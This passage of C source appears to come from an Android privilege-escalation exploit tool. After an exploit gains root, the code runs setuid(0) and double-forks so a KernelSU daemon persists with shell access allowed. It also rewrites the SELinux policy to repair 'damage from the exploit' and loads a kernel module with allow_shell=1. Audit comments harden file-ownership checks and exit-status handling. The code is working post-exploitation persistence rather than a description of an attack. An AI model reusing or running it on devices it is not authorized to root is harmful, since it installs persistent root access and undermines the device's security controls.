    if (strcmp(de->d_name, ".") == 0 || strcmp(de->d_name, "..") == 0) {
      continue;
    }
    char path[512];
    snprintf(path, sizeof(path), "%s/%s", dir, de->d_name);
    struct stat st;
    if (lstat(path, &st) != 0) {
      continue;
    }
    if (S_ISDIR(st.st_mode)) {
      if (magica_find_libksud_recursive(path, pkg, depth - 1, out)) {
        closedir(d);
        return 1;
      }
    } else if (S_ISREG(st.st_mode) && strcmp(de->d_name, "libksud.so") == 0 &&
               (pkg == NULL || pkg[0] == '\0' || strstr(path, pkg) != NULL)) {
      /*
       * AUDIT A-13 (round 25, 2026-12-12): this path is exec'd as ROOT by the
       * root child (setuid(0) before execl), so it must meet the same trust
       * bar as the .ko path — magica_read_file() refuses a module whose owner
       * is neither root nor shell, and refuses group/world-writable files.
       * Before this check the only requirements were "regular file named
       * libksud.so" and "path string contains <pkg>", so any installed app
       * whose package name merely CONTAINS "me.weishu.kernelsu" could ship a
       * libksud.so that the exploit then executed with uid 0 and full caps.
       *
       * /data/app/<...>/lib/arm64/libksud.so inside a real manager install is
       * root-owned by the package manager; the operator-supplied
       * KSU_LIBKSUD_PATH (usually /data/local/tmp) is shell-owned, and that
       * path is handled separately above.
       */
      if (st.st_uid != 0 && st.st_uid != 2000) {
        pr_warning("magica: libksud %s has unexpected owner uid=%u — "
                   "refusing to exec it as root\n",
                   path, (unsigned)st.st_uid);
        fsync(STDERR_FILENO);
        continue;
      }
      if (st.st_mode & (S_IWGRP | S_IWOTH)) {
        pr_warning("magica: libksud %s is group/world-writable (mode=%06o) — "
                   "refusing to exec it as root\n",
                   path, (unsigned)st.st_mode);
        fsync(STDERR_FILENO);
        continue;
      }
      snprintf(out, 512, "%s", path);
      closedir(d);
      return 1;
    }
  }
  closedir(d);
  return 0;
}

/* magica_install_kernelsu_aso(): a.so install_kernelsu parity. Execs
 * libksud.so in "late-load" mode (module load + persistent daemon).
 * libksud.so comes from KSU_LIBKSUD_PATH env or a KSU manager app under
 * /data/app. Returns 1 on success; *result gets -1 (init), 19 (ENODEV
 * timeout) or is left alone on success. */
int magica_install_kernelsu_aso(int *result) {
  if (result) {
    *result = -1;
  }
  if (magica_ksu_probe_loaded()) {
    pr_info("magica: KernelSU already loaded (a.so probe)\n");
    fsync(STDERR_FILENO);
    return 1;
  }
  const char *pkg = getenv("KSU_MANAGER_PACKAGE");
  if (!pkg || !pkg[0]) {
    pkg = "me.weishu.kernelsu";
  }
  /* ksud late-load accepts --kmi <KMI> instead of auto-detecting. Pass the
   * env override KSU_KMI, else this device's KMI. */
  const char *kmi = getenv("KSU_KMI");
  if (!kmi || !kmi[0]) {
    kmi = "android15-6.6";
  }
  char path[512];
  const char *libksud = getenv("KSU_LIBKSUD_PATH");
  if (libksud && libksud[0] && access(libksud, X_OK) == 0) {
    snprintf(path, sizeof(path), "%s", libksud);
  } else if (magica_find_libksud_recursive("/data/app", pkg, 8, path)) {
    /* found under /data/app */
  } else {
    pr_warning("magica: KernelSU official libksud.so not found pkg=%s\n",
               pkg);
    fsync(STDERR_FILENO);
    return 0;
  }
  pid_t pid = fork();
  int ok = 0;
  if (pid < 0) {
    ok = 0;
  } else if (pid == 0) {
    /* child: become root, then double-fork so the daemon is reparented
     * to init and survives the framework restart. Strip LD_PRELOAD so the
     * exec'd libksud.so does not re-run the exploit constructor. */
    unsetenv("LD_PRELOAD");
    if (setuid(0) != 0) {
      _exit(1);
    }
    pid_t gc = fork();
    if (gc < 0) {
      _exit(1);
    }
    if (gc != 0) {
      _exit(0); /* intermediate exits immediately */
    }
    execl(path, "ksud", "late-load", "--kmi", kmi, "--package-name", pkg,
          "--allow-shell", (char *)NULL);
    _exit(127);
  } else {
    int status = 0;
    int reaped = 0;
    for (;;) {
      pid_t w = waitpid(pid, &status, 0);
      if (w == pid) {
        reaped = 1;
        break;
      }
      if (w < 0 && errno == EINTR) {
        continue;
      }
      break; /* ECHILD or any other error: status is meaningless */
    }
    /*
     * AUDIT A-14 (round 25, 2026-12-12): two bugs here.
     *  (a) `status & 0xff7f` is not a real exit test. It masks off bit 7 and
     *      the high byte, so exit code 128 (status 0x8000) maps to 0 and reads
     *      as success, while a signal death is not distinguished properly.
     *  (b) waitpid was not checked: on ECHILD the code fell through with
     *      status == 0 and reported ok=1 — the same "weak signal" class the
     *      AUDIT M fix applied to magica_run().
     * Use WIFEXITED/WEXITSTATUS, and treat "did not reap" as not-ok. Note this
     * waits on the INTERMEDIATE process, which exits 0 immediately after the
     * double-fork, so ok here only means "the fork plumbing worked" — the real
     * success signal is the KSU probe below (that is why it exists).
     */
    if (reaped && WIFEXITED(status)) {
      ok = (WEXITSTATUS(status) == 0);
      if (!ok) {
        pr_warning("magica: late-load intermediate exited %d\n",
                   WEXITSTATUS(status));
        fsync(STDERR_FILENO);
      }
    } else {
      ok = 0;
      pr_warning("magica: late-load waitpid failed or child was signalled "
                 "(reaped=%d status=0x%x errno=%d)\n",
                 reaped, (unsigned)status, errno);
      fsync(STDERR_FILENO);
    }
  }
  pr_info("magica: KernelSU late-load exec libksud=%s pkg=%s ok=%d errno=%d\n",
          path, pkg, ok, errno);
  fsync(STDERR_FILENO);
  if (!ok) {
    return 0;
  }
  /* probe loop: 60 × 500ms = 30s (a.so parity) */
  for (int i = 0; i < 60; i++) {
    if (magica_ksu_probe_loaded()) {
      pr_info("magica: KernelSU active via late-load (libksud daemon)\n");
      fsync(STDERR_FILENO);
      return 1;
    }
    usleep(500000);
  }
  if (result) {
    *result = 19; /* ENODEV */
  }
  pr_warning("magica: late-load probe timeout (30s) — daemon did not start\n");
  fsync(STDERR_FILENO);
  return 0;
}

/* magica_load_policy(): reload the SELinux policy from the precompiled
 * blob (JoinChang ghostlock: "su -c load_policy (fix SELinux policycap)").
 * Called from the root child AFTER KSU late-load: the reload repairs any
 * selinux_state damage from the exploit and gives the restarted framework
 * a clean policy to spawn apps against (app-crash fix). KSU's kernel
 * module hooks the LSM layer directly, so the su domain survives the
 * reload. Returns 1 on success. */
int magica_load_policy(void) {
  const char *paths[] = {
      "/vendor/etc/selinux/precompiled_sepolicy",
      "/system/etc/selinux/precompiled_sepolicy",
      "/system_ext/etc/selinux/precompiled_sepolicy",
      "/sys/fs/selinux/policy",
      NULL,
  };
  int lfd = open("/sys/fs/selinux/load", O_WRONLY | O_CLOEXEC);
  if (lfd < 0) {
    pr_warning("magica: /sys/fs/selinux/load open failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    return 0;
  }
  int loaded = 0;
  for (int i = 0; paths[i] && !loaded; i++) {
    int pfd = open(paths[i], O_RDONLY | O_CLOEXEC);
    if (pfd < 0) {
      continue;
    }
    size_t cap = 8u << 20;
    char *blob = malloc(cap);
    if (!blob) {
      close(pfd);
      break;
    }
    size_t total = 0;
    ssize_t n;
    int truncated = 0;
    while ((n = read(pfd, blob + total, cap - total)) > 0) {
      total += (size_t)n;
      if (total >= cap) {
        truncated = 1;
        break;
      }
    }
    close(pfd);
    if (total > 0 && !truncated) {
      ssize_t wn = write(lfd, blob, total);
      if (wn == (ssize_t)total) {
        loaded = 1;
        pr_info("magica: load_policy OK from %s (%zu bytes)\n", paths[i],
                   total);
        fsync(STDERR_FILENO);
      } else {
        pr_warning("magica: load_policy write failed errno=%d from %s\n",
                   errno, paths[i]);
        fsync(STDERR_FILENO);
      }
    }
    free(blob);
  }
  close(lfd);
  return loaded;
}

/* wrapper honoring env: GHOSTLOCK_MAGICA_MODULE=<path>; default
 * /data/local/tmp/kernelsu.ko ; params from GHOSTLOCK_MAGICA_PARAMS */
int magica_try_load(void) {
  const char *mod = getenv("GHOSTLOCK_MAGICA_MODULE");
  if (!mod || !mod[0]) {
    mod = "/data/local/tmp/kernelsu.ko";
  }
  if (access(mod, R_OK) != 0) {
    pr_info("magica: module %s not present; skip load (place kernelsu.ko "
            "for this KMI to use Magica late-load)\n", mod);
    fsync(STDERR_FILENO);
    return 0;
  }
  const char *params = getenv("GHOSTLOCK_MAGICA_PARAMS");
  if (!params || !params[0]) {
    /* a.so's ksud late-load passes --allow-shell → module param
     * allow_shell=1. Align the default. */
    params = "allow_shell=1";
  }
  return magica_load_module(mod, params);
}
